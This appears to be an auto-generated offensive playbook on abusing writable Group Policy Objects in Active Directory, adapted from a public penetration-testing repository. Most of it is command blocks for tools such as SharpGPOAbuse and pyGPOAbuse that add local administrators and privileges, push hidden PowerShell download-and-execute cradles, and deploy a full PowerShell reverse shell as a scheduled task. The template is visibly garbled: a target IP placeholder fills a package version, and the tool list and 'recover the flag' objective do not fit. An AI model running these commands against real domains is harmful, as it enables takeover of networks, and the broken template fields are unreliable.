# Active Directory - Group Policy Objects

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9417C4DE7C386B17`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adds-group-policy-objects.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-group-policy-objects.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Look a GPLink where you have the Write right. cogiceo/GPOHound - Offensive GPO dumping and analysis tool that leverages and enriches BloodHound data.

## Concept

Look a GPLink where you have the Write right. cogiceo/GPOHound - Offensive GPO dumping and analysis tool that leverages and enriches BloodHound data.

## Objective

Reproduce the documented solution for Active Directory - Group Policy Objects and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find vulnerable GPO
- Find vulnerable GPO (command 2)
- Abuse GPO with SharpGPOAbuse
- Abuse GPO with PowerGPOAbuse

## Tools

python, file, john, git, bloodhound

## Phases

### analysis: Find vulnerable GPO

Look a GPLink where you have the Write right. cogiceo/GPOHound - Offensive GPO dumping and analysis tool that leverages and enriches BloodHound data.

```bash
Get-DomainObjectAcl -Identity "SuperSecureGPO" -ResolveGUIDs |  Where-Object {($_.ActiveDirectoryRights.ToString() -match "GenericWrite|AllExtendedWrite|WriteDacl|WriteProperty|WriteMember|GenericAll|WriteOwner")}
```

### analysis: Find vulnerable GPO (command 2)

Look a GPLink where you have the Write right. cogiceo/GPOHound - Offensive GPO dumping and analysis tool that leverages and enriches BloodHound data.

```bash
pipx install "git+https://github.com/cogiceo/GPOHound"
gpohound dump --json
gpohound dump --list --gpo-name
gpohound dump --guid 21246D99-1426-495B-9E8E-556ABDD81F94
gpohound dump --file scripts psscripts
gpohound dump --search 'VNC.*Server' --show
gpohound analysis --json
gpohound analysis --processed --object group registry
gpohound analysis --guid CCF6CAE3-E280-4109-8F9D-25461DBB5D67 --affected
gpohound analysis --computer 'SRV-PA-03.NORTH.SEVENKINGDOMS.LOCAL' --order
gpohound analysis --enrich
```

### analysis: Abuse GPO with SharpGPOAbuse

FSecureLABS/SharpGPOAbuse - SharpGPOAbuse is a .NET application written in C# that can be used to take advantage of a user's edit rights on a Group Policy Object (GPO) in order to compromise the objects that are controlled by that GPO.

```bash
# Build and configure SharpGPOAbuse
Install-Package CommandLineParser -Version {target_ip}
ILMerge.exe /out:C:\SharpGPOAbuse.exe C:\Release\SharpGPOAbuse.exe C:\Release\CommandLine.dll

# Adding User Rights
.\SharpGPOAbuse.exe --AddUserRights --UserRights "SeTakeOwnershipPrivilege,SeRemoteInteractiveLogonRight" --UserAccount bob.smith --GPOName "Vulnerable GPO"

# Adding a Local Admin
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount bob.smith --GPOName "Vulnerable GPO"

# Configuring a User or Computer Logon Script
.\SharpGPOAbuse.exe --AddUserScript --ScriptName StartupScript.bat --ScriptContents "powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/a'))\"" --GPOName "Vulnerable GPO"

# Configuring a Computer or User Immediate Task
# /!\ Intended to "run once" per GPO refresh, not run once per system
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\Admin --Command "cmd.exe" --Arguments "/c powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/a'))\"" --GPOName "Vulnerable GPO"
.\SharpGPOAbuse.exe --AddComputerTask --GPOName "VULNERABLE_GPO" --Author 'LAB.LOCAL\User' --TaskName "EvilTask" --Arguments  "/c powershell.exe -nop -w hidden -enc BASE64_ENCODED_COMMAND " --Command "cmd.exe" --Force
```

### analysis: Abuse GPO with PowerGPOAbuse

rootSySdk/PowerGPOAbuse - Powershell version of SharpGPOAbuse.

```bash
. .\PowerGPOAbuse.ps1

# Adding a localadmin
Add-LocalAdmin -Identity 'Bobby' -GPOIdentity 'SuperSecureGPO'

# Assign a new right
Add-UserRights -Rights "SeLoadDriverPrivilege","SeDebugPrivilege" -Identity 'Bobby' -GPOIdentity 'SuperSecureGPO'

# Adding a New Computer/User script
Add-ComputerScript/Add-UserScript -ScriptName 'EvilScript' -ScriptContent $(Get-Content evil.ps1) -GPOIdentity 'SuperSecureGPO'

# Create an immediate task
Add-GPOImmediateTask -TaskName 'eviltask' -Command 'powershell.exe /c' -CommandArguments "'$(Get-Content evil.ps1)'" -Author Administrator -Scope Computer/User -GPOIdentity 'SuperSecureGPO'
```

### analysis: Abuse GPO with pyGPOAbuse

Hackndo/pyGPOAbuse - Partial python implementation of SharpGPOAbuse.

```bash
# Add john user to local administrators group (Password: <REDACTED_SECRET>
./pygpoabuse.py DOMAIN/user -hashes lm:nt -gpo-id "12345677-ABCD-9876-ABCD-123456789012"

# Reverse shell example
./pygpoabuse.py DOMAIN/user -hashes lm:nt -gpo-id "12345677-ABCD-9876-ABCD-123456789012" \
    -powershell \
    -command "\$client = New-Object System.Net.Sockets.TCPClient('{target_ip}',1234);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> ';\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()" \
    -taskname "Completely Legit Task" \
    -description "Dis is legit, pliz no delete" \
    -user
```

### analysis: Abuse GPO with PowerView

Perform the documented Abuse GPO with PowerView step.

```bash
# Enumerate GPO
Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name}

# New-GPOImmediateTask to push an Empire stager out to machines via VulnGPO
New-GPOImmediateTask -TaskName Debugging -GPODisplayName VulnGPO -CommandArguments '-NoP -NonI -W Hidden -Enc AAAAAAA...' -Force
```

### analysis: Abuse GPO with StandIn

FuzzySecurity/StandIn - StandIn is a small .NET35/45 AD post-exploitation toolkit.

```bash
# Add a local administrator
StandIn.exe --gpo --filter Shards --localadmin user002

# Set custom right to a user
StandIn.exe --gpo --filter Shards --setuserrights user002 --grant "SeDebugPrivilege,SeLoadDriverPrivilege"

# Execute a custom command
StandIn.exe --gpo --filter Shards --tasktype computer --taskname Liber --author "REDHOOK\Administrator" --command "C:\I\do\the\thing.exe" --args "with args"
```

### analysis: Abuse GPO with GroupPolicyBackdoor

synacktiv/GroupPolicyBackdoor - Group Policy Objects manipulation and exploitation framework ImmediateTask_create.ini:

```bash
# Add Immediate Task to your target GPO
python3 gpb.py gpo inject --domain 'corp.com' --dc 'ad01-dc.corp.com' -k --module modules_templates/ImmediateTask_create.ini --gpo-name 'TARGET_GPO'

# Clean
python3 gpb.py gpo clean --domain 'corp.com' --dc 'ad01-dc.corp.com' -k --state-folder 'state_folders/2025_07_15_075047'
```

**Expected:** [MODULECONFIG]
name = Scheduled Tasks
type = computer

[MODULEOPTIONS]
task_type = immediate
program = cmd.exe
arguments = /c "whoami > C:\Temp\poc.txt"

[MODULEFILTERS]
filters =
    [{
        "operator": "AND",
        "type": "Computer Name",
        "value": "ad01-srv1.corp.com"
    }]

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adds-group-policy-objects.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-group-policy-objects.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
